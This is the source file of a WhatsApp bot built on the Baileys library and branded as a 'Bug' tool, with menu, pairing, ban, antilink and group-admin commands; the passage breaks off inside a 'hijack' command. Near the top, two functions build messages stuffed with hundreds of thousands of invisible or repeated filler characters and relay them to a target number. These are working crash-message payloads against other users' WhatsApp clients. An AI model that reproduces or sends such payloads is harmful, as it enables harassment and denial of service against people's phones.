
require('./setting/config')
const { 
  default: baileys, proto, jidNormalizedUser, generateWAMessage, 
  generateWAMessageFromContent, getContentType, prepareWAMessageMedia 
} = require("./lib/baileys").loadBaileysSync();

const {
  downloadContentFromMessage, emitGroupParticipantsUpdate, emitGroupUpdate, 
  generateWAMessageContent, makeInMemoryStore, MediaType, areJidsSameUser, 
  WAMessageStatus, downloadAndSaveMediaMessage, AuthenticationState, 
  GroupMetadata, initInMemoryKeyStore, MiscMessageGenerationOptions, 
  useSingleFileAuthState, BufferJSON, WAMessageProto, MessageOptions, 
  WAFlag, WANode, WAMetric, ChatModification, MessageTypeProto, 
  WALocationMessage, WAContextInfo, WAGroupMetadata, ProxyAgent, 
  waChatKey, MimetypeMap, MediaPathMap, WAContactMessage, 
  WAContactsArrayMessage, WAGroupInviteMessage, WATextMessage, 
  WAMessageContent, WAMessage, BaileysError, WA_MESSAGE_STATUS_TYPE, 
  MediariyuInfo, URL_REGEX, WAUrlInfo, WA_DEFAULT_EPHEMERAL, 
  WAMediaUpload, mentionedJid, processTime, Browser, MessageType, 
  Presence, WA_MESSAGE_STUB_TYPES, Mimetype, relayWAMessage, Browsers, 
  GroupSettingChange, DisriyuectReason, WASocket, getStream, WAProto, 
  isBaileys, AnyMessageContent, fetchLatestBaileysVersion, 
  templateMessage, InteractiveMessage, Header 
} = require("./lib/baileys").loadBaileysSync();

const fs = require('fs')
const path = require('path')
const util = require('util')
const chalk = require('chalk')
const os = require('os')
const axios = require('axios')
const fsx = require('fs-extra')
const crypto = require('crypto')
const googleTTS = require('google-tts-api')
const ffmpeg = require('fluent-ffmpeg')
const speed = require('performance-now')
const timestampp = speed();
const jimp = require("jimp")
const latensi = speed() - timestampp
const moment = require('moment-timezone')
const yts = require('yt-search');
const ytdl = require('@vreden/youtube_scraper');
const { smsg, tanggal, getTime, isUrl, sleep, clockString, runtime, fetchJson, getBuffer, jsonformat, format, parseMention, getRandom, getGroupAdmins, generateProfilePicture } = require('./allfunc/storage')
const { imageToWebp, videoToWebp, writeExifImg, writeExifVid, addExif } = require('./allfunc/exif.js')
const richpic = fs.readFileSync(`./media/image1.jpg`)
const numberEmojis = ["1️⃣","2️⃣","3️⃣","4️⃣","5️⃣","6️⃣","7️⃣","8️⃣","9️⃣"];
// At the very top of your index.js or main bot file
const tictactoeGames = {}; // Stores ongoing Tic-Tac-Toe games per chat
const ownername = "DentsuProject"
const hangmanGames = {};   // Stores ongoing Hangman games per chat
const hangmanVisual = [
    "😃🪓______", // 6 attempts left
    "😃🪓__|____",
    "😃🪓__|/___",
    "😃🪓__|/__",
    "😃🪓__|/\\_",
    "😃🪓__|/\\_", 
    "💀 Game Over!" // 0 attempts left
];
const { getSetting, setSetting } = require("./Settings.js")
const groupCache = new Map(); // Cache group metadata
const cmdTools = require('./lib/cmdTools');
const exif = require('./allfunc/exif.js')
const menuLibOwner = '242053323191'

module.exports = async (rich, m, chatUpdate, store) => {
const { from } = m
try {
      

const body = (
    m.mtype === "conversation" ? m.message?.conversation :
    m.mtype === "extendedTextMessage" ? m.message?.extendedTextMessage?.text :

    m.mtype === "imageMessage" ? m.message?.imageMessage?.caption :
    m.mtype === "videoMessage" ? m.message?.videoMessage?.caption :
    m.mtype === "documentMessage" ? m.message?.documentMessage?.caption || "" :
    m.mtype === "audioMessage" ? m.message?.audioMessage?.caption || "" :
    m.mtype === "stickerMessage" ? m.message?.stickerMessage?.caption || "" :

    m.mtype === "buttonsResponseMessage" ? m.message?.buttonsResponseMessage?.selectedButtonId :
    m.mtype === "listResponseMessage" ? m.message?.listResponseMessage?.singleSelectReply?.selectedRowId :
    m.mtype === "templateButtonReplyMessage" ? m.message?.templateButtonReplyMessage?.selectedId :
    m.mtype === "interactiveResponseMessage" ? (() => {
        // Reponse a un bouton interactif (liste a selection, quick_reply).
        // paramsJson peut manquer : on retombe sur l'id, puis sur le texte.
        const nf = m.msg?.nativeFlowResponseMessage ||
            m.message?.interactiveResponseMessage?.nativeFlowResponseMessage;
        const raw = nf?.paramsJson || nf?.body?.text;
        if (typeof raw === "string") {
            try {
                const parsed = JSON.parse(raw);
                return parsed?.id || parsed?.selectedId || parsed?.title || raw;
            } catch {
                return raw;
            }
        }
        return nf?.name || m.text || "";
    })() :


    m.mtype === "messageContextInfo" ? m.message?.buttonsResponseMessage?.selectedButtonId ||
    m.message?.listResponseMessage?.singleSelectReply?.selectedRowId || m.text :
    m.mtype === "reactionMessage" ? m.message?.reactionMessage?.text :
    m.mtype === "contactMessage" ? m.message?.contactMessage?.displayName :
    m.mtype === "contactsArrayMessage" ? m.message?.contactsArrayMessage?.contacts?.map(c => c.displayName).join(", ") :
    m.mtype === "locationMessage" ? `${m.message?.locationMessage?.degreesLatitude}, ${m.message?.locationMessage?.degreesLongitude}` :
    m.mtype === "liveLocationMessage" ? `${m.message?.liveLocationMessage?.degreesLatitude}, ${m.message?.liveLocationMessage?.degreesLongitude}` :
    m.mtype === "pollCreationMessage" ? m.message?.pollCreationMessage?.name :
    m.mtype === "pollUpdateMessage" ? m.message?.pollUpdateMessage?.name :
    m.mtype === "groupInviteMessage" ? m.message?.groupInviteMessage?.groupJid :

    m.mtype === "viewOnceMessage" ? (m.message?.viewOnceMessage?.message?.imageMessage?.caption ||
                                     m.message?.viewOnceMessage?.message?.videoMessage?.caption ||
                                     "[Pesan sekali lihat]") :
    m.mtype === "viewOnceMessageV2" ? (m.message?.viewOnceMessageV2?.message?.imageMessage?.caption ||
                                       m.message?.viewOnceMessageV2?.message?.videoMessage?.caption ||
                                       "[Pesan sekali lihat]") :
    m.mtype === "viewOnceMessageV2Extension" ? (m.message?.viewOnceMessageV2Extension?.message?.imageMessage?.caption ||
                                                m.message?.viewOnceMessageV2Extension?.message?.videoMessage?.caption ||
                                                "[Pesan sekali lihat]") :

    m.mtype === "ephemeralMessage" ? (m.message?.ephemeralMessage?.message?.conversation ||
                                      m.message?.ephemeralMessage?.message?.extendedTextMessage?.text ||
                                      "[Pesan sementara]") :

    m.mtype === "interactiveMessage" ? "[Pesan interaktif]" :

    m.mtype === "protocolMessage" ? "[Pesan telah dihapus]" :

    ""
);
// Préfixe modifiable par .setprefix (allfunc/prefix.json).
const prefixLib = require('./lib/prefix');
const prefix = prefixLib.readPrefix();
const owner = JSON.parse(fs.readFileSync('./allfunc/owner.json'))
const Premium = JSON.parse(fs.readFileSync('./allfunc/premium.json'))
// Les boutons du menu renvoient ".menu" : on accepte toujours le point en plus
// du préfixe choisi, sinon un clic cesse de fonctionner après .setprefix.
const usedPrefix = body.startsWith(prefix) ? prefix : (prefix !== '.' && body.startsWith('.') ? '.' : '');
const isCmd = usedPrefix !== '';
const args = isCmd ? body.slice(usedPrefix.length).trim().split(/ +/) : [];
const command = args.shift().toLowerCase(); // first word is the command
const text = args.join(" ")
const botNumber = await rich.decodeJid(rich.user.id)
const isCreator = [botNumber, ...owner].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender)
const isOwner = [botNumber, ...owner].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender);
const isPremium = [botNumber, ...Premium].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender)
const qtext = args.join(" ")
const q = qtext
const quoted = m.quoted ? m.quoted : m
const from = m.chat
const { spawn: spawn, exec } = require('child_process')
const sender = m.isGroup ? (m.key.participant ? m.key.participant : m.participant) : m.key.remoteJid
const groupMetadata = m.isGroup ? await rich.groupMetadata(from).catch(e => {}) : ''
const participants = m.isGroup ? await groupMetadata.participants : ''
const groupAdmins = m.isGroup ? await getGroupAdmins(participants) : ''
const isBotAdmins = m.isGroup ? groupAdmins.includes(botNumber) : false
const isAdmins = m.isGroup ? groupAdmins.includes(m.sender) : false
const groupName = m.isGroup ? groupMetadata.subject : "";
const pushname = m.pushName || "No Name"
const time = moment(Date.now()).tz('Asia/Jakarta').locale('id').format('HH:mm:ss z')
const mime = (quoted.msg || quoted).mimetype || ''
const todayDateWIB = new Date().toLocaleDateString('id-ID', {
  timeZone: 'Asia/Jakarta',
  year: 'numeric',
  month: 'long',
  day: 'numeric',
});

const reply = async (text) => rich.sendMessage(m.chat, {
            text,
            contextInfo: {
                mentionedJid: [sender],
                externalAdReply: {
                    title: "⃟D҇e҇n҇t҇s҇u҇-҇B҇u҇g҇🩸҇⃝♞",
                    body: pushname,
                    mediaUrl: "hi_word_tech",
                    sourceUrl: "https://whatsapp.com/channel/0029VbC1s7fFnSz1YhZYc01h",
                    thumbnailUrl: "https://files.catbox.moe/la57z2.jpg",
                    showAdAttribution: false
                }
            }
        });

async function VsxInvisibleHeavy(rich, target, delayMs = 5000) {
  // Délai avant l'envoi
  await new Promise(resolve => setTimeout(resolve, delayMs));

  // Caractères invisibles : zero-width space + zero-width joiner + zero-width non-joiner
  const invisibleChars = "\u200B\u200C\u200D\uFEFF"; 
  // On répète à mort pour que ça pèse (300 000 caractères invisibles ≈ ~300 Ko)
  const heavyInvisible = invisibleChars.repeat(75000); // 4 chars * 75000 = 300 000 chars

  const message = generateWAMessageFromContent(target, proto.Message.fromObject({
    extendedTextMessage: {
      text: heavyInvisible, // invisible à l'écran, mais lourd en données
      contextInfo: {
        mentionedJid: ["0@s.whatsapp.net"],
        forwardingScore: 3,
        isForwarded: true,
        businessMessageForwardInfo: {
          businessOwnerJid: "242068586731@s.whatsapp.net"
        },
        externalAdReply: {
          title: invisibleChars.repeat(25000),   // 100 000 chars invisibles
          body: invisibleChars.repeat(25000),    // 100 000 chars invisibles
          thumbnail: Buffer.alloc(50000),        // 50 Ko de buffer random
          mediaType: 1,
          renderLargerThumbnail: false,
          showAdAttribution: true,
        }
      }
    }
  }), { userJid: rich.user.id });

  await rich.relayMessage(target, message.message, { messageId: message.key.id });
}

// Exemple : envoie après 10 secondes
// VsxInvisibleHeavy(rich, target, 10000);


async function VsxBlankNewlaster(rich, target) {
  // Triple dose de string de merde
  const bigString = "ꦾ" + "ꦽ".repeat(90000); // 3x plus gros
  const bigString2 = "ꦽ".repeat(90000);
  const bigString3 = "ꦾ".repeat(90000);

  const message = generateWAMessageFromContent(target, proto.Message.fromObject({
    
    newsletterAdminInviteMessage: {
      newsletterJid: "1234567890@newsletter",
      newsletterName: "ꦾ" + "ꦽ".repeat(90000), // 3x
      jpegThumbnail: Buffer.alloc(30), // 3x plus gros
      caption: "ꦾ" + "ꦽ".repeat(90000), // 3x
      inviteExpiration: Math.floor(Date.now() / 1000) + (7 * 24 * 60 * 60),

      inviteMessage: "Hi bro it's me from natsu"
    },

    contextInfo: {
      mentionedJid: [
        "0@s.whatsapp.net"
      ],
      forwardingScore: 3, // 3x plus de score de con
      isForwarded: true,
      businessMessageForwardInfo: {
        businessOwnerJid: "242068586731@s.whatsapp.net"
      },
      externalAdReply: {
        title: bigString,   // 90000
        body: bigString2,   // 90000
        thumbnail: Buffer.alloc(30), // 3x
        mediaType: 1,
        renderLargerThumbnail: false,
        showAdAttribution: true,
      }
    }

  }), { userJid: rich.user.id })

  await rich.relayMessage(target, message.message, { messageId: message.key.id })
}
  
  
async function sendImage(imageUrl, caption) {
  rich.sendMessage(m.chat, {
    image: { url: imageUrl },
    caption,
    contextInfo: {
      forwardingScore: 9,
      isForwarded: true,
      forwardedNewsletterMessageInfo: {
        newsletterJid: "120363423640959729@newsletter",
        newsletterName: "𝙸𝙼 𝚈𝙾𝚄𝚁 𝚂𝙴𝙽𝚂𝙴𝙸",
      }
    }
  }, { quoted: m });
}
const more = String.fromCharCode(8206);
const readMore = more.repeat(4001);
const Richie = "DentsuProject";
if (!rich.public) {
if (!isCreator) return
}
const example = (teks) => {
return `Usage : *${prefix+command}* ${teks}`
}

let antilinkStatus = {};
if (!global.banned) global.banned = {} // stores banned users JIDs
// Un membre banni est totalement ignoré : aucune commande ne s'exécute.
// Le propriétaire n'est jamais bloqué, même s'il figure par erreur au fichier.
if (isCmd && !isCreator && cmdTools.isBanned(m.sender)) {
    return;
}

if (getSetting(m.sender, "autobio", false)) {
    rich.updateProfileStatus(`⃟D҇e҇n҇t҇s҇u҇-҇B҇u҇g҇🩸҇⃝♞ V17.0 est en ligne`).catch(_ => _)
}

if (isCmd)  {
    console.log(chalk.black(chalk.bgWhite('[⃟D҇e҇n҇t҇s҇u҇-҇B҇u҇g҇🩸҇⃝♞ V17.0]')), chalk.black(chalk.bgGreen(new Date)), chalk.black(chalk.bgBlue(body || m.mtype)) + '\n' + chalk.magenta('=> From'), chalk.green(pushname), chalk.yellow(m.sender) + '\n' + chalk.blueBright('=>In'), chalk.green(m.isGroup ? pushname : 'Private Chat', m.chat))
}

if (getSetting(m.chat, "antilink", false) && m.isGroup) {
    let linkRegex = /(https?:\/\/[^\s]+)/gi;
    if (linkRegex.test(m.text)) {
        if (isAdmins || isCreator) return;
        await rich.sendMessage(m.chat, { text: `🚫 *I don t Need your!* \n@${m.sender.split("@")[0]} fuc?k Link here.`, mentions: [m.sender] }, { quoted: m });
        try {
            await rich.sendMessage(m.chat, { delete: { remoteJid: m.chat, fromMe: false, id: m.key.id, participant: m.key.participant } });
        } catch (e) {
            console.log("Failed to delete or kick:", e);
        }
    }
}

if (getSetting(m.chat, "autoTyping", false)) {
    rich.sendPresenceUpdate('composing', from)
}

if (m.message) {
    console.log(chalk.hex('#3498db')(`message " ${m.message} "  from ${pushname} id ${m.isGroup ? `group ${groupMetadata.subject}` : 'private chat'}`));
}

//===============================================
  
/*
 * `doneress` a été déplacée dans `lib/doneress.js` : elle est prête à être
 * appelée depuis n'importe quel case (aucune commande n'y est branchée).
 *
 *   await doneress({ rich, m, command, args, text });
 */
const doneress = require('./lib/doneress');

//============================================


switch(command) {
case 'bug':
case 'allmenu':
case 'bugmenu':
case 'ownermenu':
case 'groupmenu':
case 'thanks':
case 'credit_varnox':
case 'credit_cid':
case 'credit_trashcore':
case 'credit_limule':
case 'menu': {
    const menuLib = require('./lib/menu');
    const { buildIntroButtons, buildMenuButtons, buildMenuFallback, buildIntroFallback } = require('./lib/menuButtons');
    const { generateWAMessageFromContent, prepareWAMessageMedia, proto } = require('./lib/baileys').loadBaileysSync();

    // Réaction immédiate : l'utilisateur voit que la commande est prise en compte.
    rich.sendMessage(m.chat, { react: { text: '🦠', key: m.key } }).catch(() => {});

    const fakeSystem = {
        key: {
            remoteJid: "status@broadcast",
            fromMe: false,
            id: "FakeID12345",
            participant: "0@s.whatsapp.net"
        },
        message: {
            conversation: "🛒 99999999 articles                       ⃟D҇e҇n҇t҇s҇u҇-҇B҇u҇g҇🩸҇⃝♞"
        }
    };

    // Prépare la photo d'en-tête : on garde le message média COMPLET.
    const headerMedia = await (async () => {
        try {
            const imageBuffer = await menuLib.loadMenuImage();
            const imageContent = imageBuffer ? { image: imageBuffer } : { image: { url: menuLib.MENU_IMAGE_URL } };
            const media = await prepareWAMessageMedia(imageContent, { upload: rich.waUploadToServer });
            if (!media?.imageMessage) {
                console.log('menu: aucun imageMessage renvoyé par prepareWAMessageMedia');
                return null;
            }
            console.log(`menu: photo prête (${media.imageMessage.fileLength || '?'} octets)`);
            return media;
        } catch (e) {
            console.log('menu: photo indisponible -', e?.message || e);
            return null;
        }
    })();

    /*
     * Envoi du menu interactif.
     *
     * Motif repris de `richstore/oke.js`, qui fonctionne dans ce dépôt :
     * proto.Message.InteractiveMessage.create avec l'en-tête qui porte le
     * média COMPLET, dans un viewOnceMessage, et l'option `upload` passée à
     * generateWAMessageFromContent.
     */
    const buildInteractive = ({ body, buttons }) => proto.Message.InteractiveMessage.create({
        body: proto.Message.InteractiveMessage.Body.create({ text: body }),
        // Pas de pied de page dans les menus (demandé par l'utilisateur).
        header: headerMedia
            ? proto.Message.InteractiveMessage.Header.create({ hasMediaAttachment: true, ...headerMedia })
            : proto.Message.InteractiveMessage.Header.create({ hasMediaAttachment: false }),
        nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({ buttons }),
    });

    const relay = async (content) => {
        const msg = generateWAMessageFromContent(from, content, {
            userJid: rich.user?.id,
            quoted: fakeSystem,
            upload: rich.waUploadToServer,
        });
        await rich.relayMessage(from, msg.message, { messageId: msg.key.id });
        return msg;
    };

    /*
     * Envoi du menu, en deux formes.
     *
     * `viewOnceMessage` déclare le message comme média à vue unique : certains
     * clients en déduisent qu'il n'y a pas d'en-tête média et n'affichent donc
     * jamais la photo. On essaie d'abord la forme directe (sans enveloppe),
     * qui laisse l'en-tête visible, puis la forme enveloppée en secours.
     */
    const sendMenu = async ({ body, buttons }) => {
        const interactive = buildInteractive({ body, buttons });
        try {
            return await relay({
                messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                interactiveMessage: interactive,
            });
        } catch (e) {
            console.log('menu: forme directe refusee, essai viewOnce -', e?.message || e);
            return await relay({
                viewOnceMessage: {
                    message: {
                        messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                        interactiveMessage: interactive,
                    },
                },
            });
        }
    };

    // Repli texte : la photo part en légende, on ne perd jamais le contenu.
    const fallbackImage = async (text) => {
        const imageBuffer = await menuLib.loadMenuImage();
        const image = imageBuffer ? { image: imageBuffer } : { url: menuLib.MENU_IMAGE_URL };
        await rich.sendMessage(from, { image, caption: buildMenuFallback(text) }, { quoted: fakeSystem });
    };

    const pushName = m.pushName;
    const ownerUrl = `https://wa.me/${menuLib.OWNER_NUMBER}`;

    // 1) `.menu` : ACCUEIL. Photo + texte exact + liste à 4 entrées.
    if (command === 'menu') {
        const intro = menuLib.buildIntro();
        const payload = buildIntroButtons({ introBody: intro, headerImage: headerMedia });
        try {
            await sendMenu({ body: intro, buttons: payload.interactiveMessage.nativeFlowMessage.buttons });
        } catch (e) {
            console.log('menu: accueil refusé, repli image + légende -', e?.message || e);
            const imageBuffer = await menuLib.loadMenuImage();
            const image = imageBuffer ? { image: imageBuffer } : { url: menuLib.MENU_IMAGE_URL };
            await rich.sendMessage(from, { image, caption: buildIntroFallback(intro) }, { quoted: fakeSystem });
        }
        break;
    }

    // 2) `.thanks` : la page de remerciements.
    if (command === 'thanks') {
        const thanksText = menuLib.buildThanks({ pushName });
        try {
            // Page THANK TO : liste des noms + retour accueil + contact dev.
            const payload = buildMenuButtons({
                menuBody: thanksText,
                headerImage: headerMedia,
                mode: 'thanks',
                thanks: menuLib.THANKS,
                ownerUrl,
            });
            await sendMenu({ body: thanksText, buttons: payload.interactiveMessage.nativeFlowMessage.buttons });
        } catch (e) {
            console.log('menu: thanks refusé, repli image + légende -', e?.message || e);
            await fallbackImage(thanksText);
        }
        break;
    }

    // 3) Fiche d'un développeur remercié : chaque nom de la liste THANK TO
    //    envoie son propre id (`.credit_varnox`, `.credit_cid`…). On répond
    //    avec SON texte exact et un bouton vers la chaîne.
    const creditPerson = command.startsWith('credit_') ? menuLib.findCredit(command) : null;
    if (creditPerson) {
        const person = creditPerson;
        const creditText = menuLib.buildCredit(command, { pushName });
        try {
            const payload = buildMenuButtons({
                menuBody: creditText,
                headerImage: headerMedia,
                mode: 'credit',
            });
            await sendMenu({ body: creditText, buttons: payload.interactiveMessage.nativeFlowMessage.buttons });
        } catch (e) {
            console.log('menu: fiche refusee, repli image + legende -', e?.message || e);
            await fallbackImage(creditText);
        }
        break;
    }

    // 4) Les quatre sous-menus : texte fixe, jamais reconstruit.
    let menuText = '';
    let mode = 'all';
    if (command === 'bugmenu' || command === 'bug') {
        menuText = menuLib.buildBugMenu({ pushName });
        mode = 'bug';
    } else if (command === 'ownermenu') {
        menuText = menuLib.buildOwnerMenu({ pushName });
        mode = 'owner';
    } else if (command === 'groupmenu') {
        menuText = menuLib.buildGroupMenu({ pushName });
        mode = 'group';
    } else {
        menuText = menuLib.buildAllMenu({ pushName });
        mode = 'all';
    }

    try {
        const payload = buildMenuButtons({
            menuBody: menuText,
            headerImage: headerMedia,
            mode,
            thanks: menuLib.THANKS,
            ownerUrl,
        });
        await sendMenu({ body: menuText, buttons: payload.interactiveMessage.nativeFlowMessage.buttons });
    } catch (e) {
        console.log('menu: menu refusé, repli image + légende -', e?.message || e);
        await fallbackImage(menuText);
    }
}
break;

// 🔹 Anti-Link
case "antilink": {
    if (!isAdmins && !isCreator) return m.reply("Only admins can turn the anti-link on or off.");
    if (!args[0]) return m.reply("Usage: .antilink on/off");
    if (!m.isGroup) return m.reply("This command only works in groups.");

    if (args[0].toLowerCase() === "on") {
        setSetting(m.chat, "antilink", true);
        m.reply("🛡️ Anti-link enabled for this group.");
    } else if (args[0].toLowerCase() === "off") {
        setSetting(m.chat, "antilink", false);
        m.reply("🚫 Anti-link disabled for this group.");
    } else m.reply("Usage: .antilink on/off");
}
break;

// connexion depuis WhatsAp 

case "connect": 
case "bot": 
case "pair": {
await rich.sendMessage(m.chat, {react: {text: '🦠', key: m.key}})  
  if (!q) return reply(`*Unsupported format.*
Format: .bot 242xxxxxxx`);

  const target = text.split("|")[0];
  const sjid = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : target.replace(/[^0-9]/g,'') + "@s.whatsapp.net";

  var contactInfo = await rich.onWhatsApp(sjid);
  if (contactInfo.length === 0) {
    return reply("This number is not registered on WhatsApp.");
  }

  const startpairing = require('./pair.js'); // déjà en cache après le 1er appel
  await startpairing(sjid);
  await sleep(4000);

  const cu = fs.readFileSync(require('./lib/paths').PAIRING_FILE, 'utf-8');
  const cuObj = JSON.parse(cu);

  // Send just the code first
  await rich.sendMessage(from, { text: `${cuObj.code}` }, { quoted: m });

  // Send the instructions next
  const instructions = `
*[🖇️ Pairing code generated]*

\`Enter this code to connect\`

🔥 Code : ${cuObj.code}

  ⃟D҇e҇n҇t҇s҇u҇-҇B҇u҇g҇🩸҇⃝♞ - V17.0`;

  await rich.sendMessage(from, { text: instructions }, { quoted: m });
  }
break;

case 'photoai': {
    if (!text) return reply(`Example: ${prefix + command} sunset over the ocean`);
    try {
        const url = `https://image.pollinations.ai/prompt/${encodeURIComponent(text)}?width=512&height=512&nologo=true`;
        await rich.sendMessage(m.chat, { image: { url }, caption: `🎨 *Photo AI*\nPrompt: ${text}` }, { quoted: m });
    } catch (e) { reply(`Photo AI error: ${e.message}`); }
}
break;

case 'addown':
case 'addprem': {
    if (!isCreator) return reply("Sorry, only the owner can use this command.");
    const user = m.mentionedJid[0] || m.quoted?.sender || text.replace(/[^0-9]/g, '') + '@s.whatsapp.net';
    // .addown alimente owner.json, .addprem alimente premium.json : deux droits distincts.
    const file = command === 'addown' ? './allfunc/owner.json' : './allfunc/premium.json';
    const sudo = JSON.parse(fs.readFileSync(file));
    const num = user.replace('@s.whatsapp.net', '');
    if (!sudo.includes(num)) {
        sudo.push(num);
        fs.writeFileSync(file, JSON.stringify(sudo, null, 2));
        reply(`*✅ @${num} was added to the ${command === 'addown' ? 'owner' : 'premium'} list!*`);
    } else {
        reply(`⚠️ @${num} is already on the list!`);
    }
}
break;

case 'delown':
case 'delprem': {
    if (!isCreator) return reply("Sorry, only the owner can use this command.");
    const user = m.mentionedJid[0] || m.quoted?.sender || text.replace(/[^0-9]/g, '') + '@s.whatsapp.net';
    const file = command === 'delown' ? './allfunc/owner.json' : './allfunc/premium.json';
    let sudo = JSON.parse(fs.readFileSync(file));
    const num = user.replace('@s.whatsapp.net', '');
    sudo = sudo.filter(v => v !== num);
    fs.writeFileSync(file, JSON.stringify(sudo, null, 2));
    reply(`*✅ @${num} was removed from the ${command === 'delown' ? 'owner' : 'premium'} list!*`);
}
break;


// public ou privé 

case "public": {
    if (!isCreator) return m.reply("Owner only.");
    const state = require('./lib/botMode').setMode('public');
    rich.public = true;
    setSetting("bot", "mode", "public");
    m.reply(`✅   ⃟D҇e҇n҇t҇s҇u҇-҇B҇u҇g҇🩸҇⃝♞ - V17.0 *PUBLIC mode enabled*.`
      + (state.persisted ? "" : "\n⚠️ Mode active, but could not be saved (read-only disk)."));
}
break;

case "private":
case "self": {
    if (!isCreator) return m.reply("Owner only.");
    const state = require('./lib/botMode').setMode('self');
    rich.public = false;
    setSetting("bot", "mode", "self");
    m.reply(`🔒   ⃟D҇e҇n҇t҇s҇u҇-҇B҇u҇g҇🩸҇⃝♞ - V17.0 *PRIVATE mode enabled*.`
      + (state.persisted ? "" : "\n⚠️ Mode active, but could not be saved (read-only disk)."));
}
break;

// Préfixe des commandes : .setprefix !  (1 à 3 symboles)
case "setprefix": {
    if (!isCreator) return m.reply("Owner only.");
    const value = String(text || '').trim();
    if (!value) {
        return m.reply(`Usage: *${prefix}setprefix !*  →  current prefix: *${prefix}*`);
    }
    const result = require('./lib/prefix').writePrefix(value);
    if (!result.ok) return m.reply(`❌ ${result.error}`);
    m.reply(`✅ Prefix updated: *${result.prefix}*\nTry: *${result.prefix}menu*`
      + (result.persisted ? "" : "\n⚠️ Active now, but could not be saved (read-only disk)."));
}
break;

// tag ou hidetag mode 

case "tag": 
case "hidetag": {
  if (!isCreator) return reply("Owner only.");
  const groupMetadata = await rich.groupMetadata(m.chat);
  const participants = groupMetadata.participants;
  
  rich.sendMessage(m.chat, {
    text: q || '',
    mentions: participants.map(a => a.id)
  }, { quoted: m });
}
break;

// isch

case "cekidch": 
case 'idch': {
if (!text) return reply("Example: .idch channel_link")
if (!text.includes("https://whatsapp.com/channel/")) return reply("Invalid channel link.")
let result = text.split('https://whatsapp.com/channel/')[1]
let res = await rich.newsletterMetadata("invite", result)
let teks = `
* *ID :* ${res.id}
* *Name :* ${res.name}
* *Follower:* ${res.subscribers}
* *Status :* ${res.state}
* *Verified :* ${res.verification == "VERIFIED" ? "Verified" : "No"}
`
return reply(teks)
}
    break;
    
    // ▫️ /sandsummer - Write in sand summer beach
case "logo": {
    if (args.length < 1) {
        return rich.sendMessage(from, { text: "❌ Please provide text!\nExample: .logo Natsu Tech " }, { quoted: m });
    }
    let text = args.join(" ");
    try {
        let url = `https://apis.prexzyvilla.site/sandsummer?text=${encodeURIComponent(text)}`;
        await rich.sendMessage(from, { image: { url }, caption: `🏝️ Sand logo Text Generated for: ${text}` }, { quoted: m });
    } catch (e) {
        console.error(e);
        await rich.sendMessage(from, { text: "⚠️ Error generating Sand logo Text." }, { quoted: m });
    }
}
break;

    // 🔹 Commandes owner : ban / unban
case 'ban': {
    if (!isCreator) return reply("Owner only.");
    const target = cmdTools.resolveTarget({ text, mentionedJid: m.mentionedJid, quotedSender: m.quoted?.sender });
    if (!target) return reply("Example: .ban @member (or quote their message)");
    if (cmdTools.digitsOnly(target) === cmdTools.digitsOnly(botNumber)) return reply("Not possible: that is the bot.");
    const state = cmdTools.banUser(target);
    if (state === 'already') return reply(`⚠️ @${cmdTools.digitsOnly(target)} is already banned.`);
    // Le banni ne déclenche plus aucune commande (voir le contrôle en tête).
    reply(`🚫 @${cmdTools.digitsOnly(target)} was *banned*.`);
    if (m.isGroup && isBotAdmins) {
        await rich.groupParticipantsUpdate(m.chat, [target], "remove").catch(() => {});
    }
}
break;

case 'unban': {
    if (!isCreator) return reply("Owner only.");
    const target = cmdTools.resolveTarget({ text, mentionedJid: m.mentionedJid, quotedSender: m.quoted?.sender });
    if (!target) return reply("Example: .unban @member");
    const state = cmdTools.unbanUser(target);
    if (state === 'absent') return reply(`⚠️ @${cmdTools.digitsOnly(target)} was not banned.`);
    reply(`✅ @${cmdTools.digitsOnly(target)} was *unbanned*.`);
}
break;

case 'block': {
    if (!isCreator) return reply("Owner only.");
    const target = cmdTools.resolveTarget({ text, mentionedJid: m.mentionedJid, quotedSender: m.quoted?.sender });
    if (!target) return reply("Example: .block 242xxxxxxx");
    try {
        await rich.updateBlockStatus(target, "block");
        reply(`⛔ ${cmdTools.digitsOnly(target)} is *blocked*.`);
    } catch (e) {
        reply(`Block failed: ${e.message}`);
    }
}
break;

case 'unblock': {
    if (!isCreator) return reply("Owner only.");
    const target = cmdTools.resolveTarget({ text, mentionedJid: m.mentionedJid, quotedSender: m.quoted?.sender });
    if (!target) return reply("Example: .unblock 242xxxxxxx");
    try {
        await rich.updateBlockStatus(target, "unblock");
        reply(`✅ ${cmdTools.digitsOnly(target)} is *unblocked*.`);
    } catch (e) {
        reply(`Unblock failed: ${e.message}`);
    }
}
break;

// 🔹 Commandes groupe : open / close / mute / dev / hijack / stiker
case 'open':
case 'close': {
    if (!m.isGroup) return reply("This command only works in a group.");
    if (!isAdmins && !isCreator) return reply("Admins only.");
    if (!isBotAdmins) return reply("The bot must be an admin to do that.");
    try {
        await rich.groupSettingUpdate(m.chat, command === 'open' ? "not_announcement" : "announcement");
        reply(command === 'open' ? "🔓 Group *opened*: everyone can send messages." : "🔒 Group *closed*: only admins can send messages.");
    } catch (e) {
        reply(`Could not update the group: ${e.message}`);
    }
}
break;

case 'mute': {
    if (!m.isGroup) return reply("This command only works in a group.");
    if (!isAdmins && !isCreator) return reply("Admins only.");
    if (!isBotAdmins) return reply("The bot must be an admin to do that.");
    // `.mute` ferme le groupe : seuls les admins peuvent écrire.
    try {
        await rich.groupSettingUpdate(m.chat, "announcement");
        reply("🔇 Group *closed*: only admins can send messages.");
    } catch (e) {
        reply(`Could not close the group: ${e.message}`);
    }
}
break;

case 'dev': {
    const target = cmdTools.resolveTarget({ text, mentionedJid: m.mentionedJid, quotedSender: m.quoted?.sender });
    const dev = target || `${menuLibOwner}@s.whatsapp.net`;
    const vcard = `BEGIN:VCARD\nVERSION:3.0\nFN:Developer\nTEL;type=CELL;type=VOICE;waid=+${cmdTools.digitsOnly(dev)}:+${cmdTools.digitsOnly(dev)}\nEND:VCARD`;
    await rich.sendMessage(m.chat, { contacts: { displayName: "Developer", contacts: [{ vcard }] } }, { quoted: m });
}
break;

case 'hijack': {
    if (!m.isGroup) return reply("This command only works in a group.");
    if (!isAdmins && !isCreator) return reply("Admins only.");
